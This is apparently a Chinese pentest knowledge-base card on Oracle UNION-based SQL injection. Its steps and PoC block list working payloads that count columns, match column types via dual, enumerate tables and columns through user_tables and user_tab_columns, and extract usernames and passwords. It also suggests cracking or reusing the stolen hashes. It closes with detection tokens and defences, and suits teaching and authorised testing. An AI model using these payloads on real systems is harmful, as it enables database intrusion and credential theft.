---
id: web-generic-sqli-oracle-union-type-sensitive-dual-enumeration
title: Oracle 联合查询注入：order by 定列数、按列类型配 union select 与 dual，经 user_tables/user_tab_columns 枚举并取数
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-union-type-sensitive-dual-enumeration
tags:
- sqli
- oracle
- union
- enumeration
- dual
- inband
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T06:54:08+08:00'
  notes: 已对照原文与 37 张图核对：img01-04 的 and 1=1/1=2、order by 2/3 定 2 列；img05 'null','null' from dual 回显；img06/07 sys_context→SYSTEM、v$instance→XE；img08-10 user_tables rownum/not in/like %user% 枚举到 LOGMNR_SESSION_EVOLVE$、LOGMNR_GLOBAL$、sns_users；img11-13 user_tab_columns/取数翻页；img14 MD5 解出 392118；img15 || 拼接美化。SQL 函数与语法（dual、rownum、not in、||）与原文一致。判重：与 union-seven-step（非 Oracle 通用流程）、pentest-recon-oracle-injection（信息收集查询清单）、numeric-literal-suffix WAF 绕过卡均不同链，dup-scan 无本卡 pair。原文未给版本，已 --clear。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-union-type-sensitive-dual-enumeration/
draft: false
kb_aliases:
- Oracle union 注入
- union select 'null' from dual
- Oracle 显错注入
- user_tables 枚举
- user_tab_columns 列名
- rownum 逐条取表名
- 管道符拼接美化输出
---

## 一句话结论

Oracle 的 UNION 注入与 MySQL 的关键差异是「列类型敏感」：不能用 `union select 1,2` 强行占位，字符型列必须给字符串（如 `'null'`）、数值列给数字，常量查询还要 `from dual`；按此拼出回显位后，可用 `sys.v_$version`、`sys_context('userenv','current_user')`、`v$instance` 取版本/用户/库名，用 `user_tables`/`user_tab_columns` 配合 `rownum` 与 `not in` 逐条枚举表名列名，最终用 `||` 拼接直接读出账号密码。

## 原理

- **类型敏感**：Oracle 联合查询要求各分支列数与数据类型兼容；MySQL 里常见的 `union select 1,2,3` 在 Oracle 中若目标列是 VARCHAR2 会报类型错误，需按每列实际类型填 `'null'` 或数字，先确定回显位。
- **dual 表**：Oracle 的 `SELECT` 必须有 `FROM`，无表常量查询用 `dual`（`union select 'null','null' from dual`）。
- **数据字典分层**：`user_tables`/`user_tab_columns` 只显示当前用户拥有的对象，无需 DBA 权限即可枚举自身 schema；表名/列名常含 `$`、大小写敏感，枚举时要按原样过滤。
- **rownum 分页枚举**：`where rownum=1` 只取第一条，配合 `table_name not in '<已获取>'` 或 `column_name not in (...)` 逐个排除已拿到的名字，即可在只有单行回显时把整个列表刷出来；也可用 `like '%user%'` 模糊定位目标表。
- **拼接美化**：Oracle 用 `||` 连接字符串，把「用户名：」等标签与字段拼在一起，一次回显多段信息（`union select '用户名：'||USER_NAME,'密码：'||USER_PWD from "sns_users" where rownum=1`）。
- **为什么能利用**：应用把参数直接拼进 SQL 且查询结果/页面回显了数据行，攻击者即可在合法 SELECT 后追加 UNION 分支，把任意查询结果塞进页面输出。

## 触发条件

- 存在 Oracle 后端的字符串型 SQL 注入点，页面会回显查询结果（有显错/数据回显位）。
- 注入点所在查询的列数可通过 `order by N` 判定（`order by 2` 正常、`order by 3` 异常即为 2 列）。
- 当前数据库账号对目标数据字典视图（`user_tables`、`user_tab_columns`、`v$instance` 等）有查询权限（自有 schema 默认可见）。

## 利用步骤

1. 判断注入：`and 1=1` 正常、`and 1=2` 异常（或延时函数佐证）。
2. 定列数：递增 `order by N` 直到页面异常，确定列数（示例为 2）。
3. 找显错位：`union select null,null from dual` 试探，再按列类型改为 `union select 'null','null' from dual`，确认字符型列位置。
4. 取库信息：
   - 版本：`union select 'null',(select banner from sys.v_$version where rownum=1) from dual`
   - 当前用户：`union select 'null',(select sys_context('userenv','current_user') from dual) from dual` 或 `select user from dual`
   - 实例名：`union select 'null',(select instance_name from V$INSTANCE) from dual`
5. 枚举表名：`union select 'null',(select table_name from user_tables where rownum=1) from dual`，再用 `table_name not in '<已获取>'` 逐条累加排除；或用 `table_name like '%user%'` 模糊定位。
6. 枚举列名：`select column_name from user_tab_columns where table_name='<表>' and rownum=1`，同样用 `not in`/`like '%USER%'` 逐步排除。
7. 取数据：`union select USER_NAME,USER_PWD from "<表>" where rownum=1`，用 `USER_NAME <> '<已获取>'` 翻页；可用 `||` 拼接标签美化输出。
8. 对拿到的哈希/密码做离线破解或复用。

## PoC

```sql
-- 列数/类型探测
?id=1 order by 2
?id=-1 union select 'null','null' from dual
-- 版本 / 用户 / 实例
?id=-1 union select 'null',(select banner from sys.v_$version where rownum=1) from dual
?id=-1 union select 'null',(select sys_context('userenv','current_user') from dual) from dual
?id=-1 union select 'null',(select instance_name from V$INSTANCE) from dual
-- 表名逐条枚举
?id=-1 union select 'null',(select table_name from user_tables where rownum=1) from dual
?id=-1 union select 'null',(select table_name from user_tables where rownum=1 and table_name not in 'LOGMNR_SESSION_EVOLVE$') from dual
-- 列名枚举
?id=-1 union select 'null',(select column_name from user_tab_columns where table_name='sns_users' and rownum=1) from dual
-- 取数据 + 美化
?id=-1 union select '用户名：'||USER_NAME,'密码：'||USER_PWD from "sns_users" where rownum=1
```

## 变体与关联

- 无显错位时退化到布尔/延时盲注（decode 条件、`dbms_pipe.receive_message`）或报错注入函数。
- 表名/列名可用 `all_tables`/`all_tab_columns`（有权限时跨 schema）或 `sys.user$` 取哈希。
- WAF 场景可用数字字面量后缀（`-1.Dunion`）、注释错位、分块传输等绕过（库内已有独立卡）。

## 检测与防御

- 检测：请求参数中出现 `union select`、`from dual`、`user_tables`、`user_tab_columns`、`v$instance`、`order by N` 等 token；单 IP 对同一参数高频递增 N 或 `rownum=1` 翻页模式。
- 防御：全部 SQL 使用绑定变量/参数化查询；数据库账号最小权限（只授予业务所需对象，不授予数据字典/系统视图不必要权限）；关闭生产环境详细报错；WAF 规则覆盖 Oracle 语法 token。
